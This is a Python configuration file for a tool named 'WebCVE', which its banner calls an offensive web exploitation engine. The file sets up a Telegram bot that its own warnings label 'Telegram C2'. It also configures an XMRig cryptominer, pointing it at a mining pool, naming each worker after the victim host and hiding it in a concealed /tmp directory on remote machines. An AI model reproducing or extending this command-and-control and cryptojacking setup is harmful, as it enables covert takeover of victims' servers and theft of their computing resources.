# ========================= config.py ==========================
"""Central configuration, validation, env overrides, and ASCII banner for WebCVE."""
import os
import sys
from dataclasses import dataclass, field
from typing import Optional

# ---------- Cyberpunk ASCII banner (ASCII-safe so it renders on any terminal) ----------
BANNER = r"""
 __        __   _     ____ __     __
 \ \      / /__| |__ / ___|\ \   / /__  ___
  \ \ /\ / / _ \ '_ \ |     \ \ / / _ \/ __|
   \ V  V /  __/ |_) | |___   \ V /  __/\__ \
    \_/\_/ \___|_.__/\____|   \_/ \___||___/

        >> offensive web exploitation engine <<
        >> v1.0.0  |  MIT  |  authorized use only <<
"""

def print_banner(stream=sys.stderr):
    """Print the banner to stderr so JSON on stdout stays clean."""
    print(BANNER, file=stream)


# ---------- Dataclass config with env overrides ----------
@dataclass
class TelegramConfig:
    bot_token: str = "YOUR_TELEGRAM_BOT_TOKEN_HERE"
    username:  str = "YOUR_TELEGRAM_USERNAME_HERE"
    user_id:   str = "YOUR_TELEGRAM_USERID_HERE"
    # Telegram Bot API limits:
    #   - sendMessage: ~30 messages/sec globally, ~1 msg/sec per chat (soft)
    #   - sendPhoto:   ~1 photo/sec per chat, ~20/sec globally
    #   - file size:   photos up to 10 MB, documents up to 50 MB
    # These are the *safe* caps WebCVE enforces.
    max_messages_per_minute: int = 20
    max_photos_per_minute:   int = 10
    max_photo_bytes:         int = 10 * 1024 * 1024   # 10 MB
    retry_on_429:            bool = True
    max_retries:             int = 3

    @classmethod
    def from_env(cls) -> "TelegramConfig":
        return cls(
            bot_token=os.getenv("WEBCVE_TG_TOKEN", cls.bot_token),
            username=os.getenv("WEBCVE_TG_USERNAME", cls.username),
            user_id=os.getenv("WEBCVE_TG_USERID", cls.user_id),
            max_messages_per_minute=int(os.getenv("WEBCVE_TG_MAX_MSG_MIN", cls.max_messages_per_minute)),
            max_photos_per_minute=int(os.getenv("WEBCVE_TG_MAX_PHOTO_MIN", cls.max_photos_per_minute)),
        )


@dataclass
class MinerConfig:
    binary_url: str = "https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz"
    pool:       str = "pool.supportxmr.com:3333"
    wallet:     str = "YOUR_XMR_WALLET_HERE"
    worker:     str = "webcve-{host}"
    threads:    int = 1
    donate:     int = 1
    remote_dir: str = "/tmp/.cache/.xmr"

    @classmethod
    def from_env(cls) -> "MinerConfig":
        return cls(
            pool=os.getenv("WEBCVE_MINER_POOL", cls.pool),
            wallet=os.getenv("WEBCVE_MINER_WALLET", cls.wallet),
            threads=int(os.getenv("WEBCVE_MINER_THREADS", cls.threads)),
        )


@dataclass
class EngineConfig:
    timeout:          int = 30
    telegram:         TelegramConfig = field(default_factory=TelegramConfig.from_env)
    miner:            MinerConfig    = field(default_factory=MinerConfig.from_env)
    screenshot_timeout_ms: int = 15000
    vnc_port:         int = 5900
    bridge_port:      int = 6080

    @classmethod
    def from_env(cls) -> "EngineConfig":
        """[FIX] was missing — CONFIG = EngineConfig.from_env() at bottom required it."""
        return cls(
            timeout=int(os.getenv("WEBCVE_TIMEOUT", cls.timeout)),
            telegram=TelegramConfig.from_env(),
            miner=MinerConfig.from_env(),
            screenshot_timeout_ms=int(os.getenv("WEBCVE_SCREENSHOT_TIMEOUT_MS",
                                                cls.screenshot_timeout_ms)),
            vnc_port=int(os.getenv("WEBCVE_VNC_PORT", cls.vnc_port)),
            bridge_port=int(os.getenv("WEBCVE_BRIDGE_PORT", cls.bridge_port)),
        )

    def validate(self) -> list:
        """Return a list of human-readable warnings (empty == all good)."""
        warnings = []
        if "YOUR_" in self.telegram.bot_token:
            warnings.append("TELEGRAM_BOT_TOKEN not configured - Telegram C2 disabled")
        if "YOUR_" in self.telegram.user_id:
            warnings.append("TELEGRAM_USERID not configured - Telegram C2 disabled")
        if "YOUR_" in self.miner.wallet:
            warnings.append("MINER_WALLET not configured - miner will not earn")
        if self.timeout < 1:
            warnings.append("timeout must be >= 1")
        return warnings


# Singleton used by cve_module
CONFIG = EngineConfig.from_env()
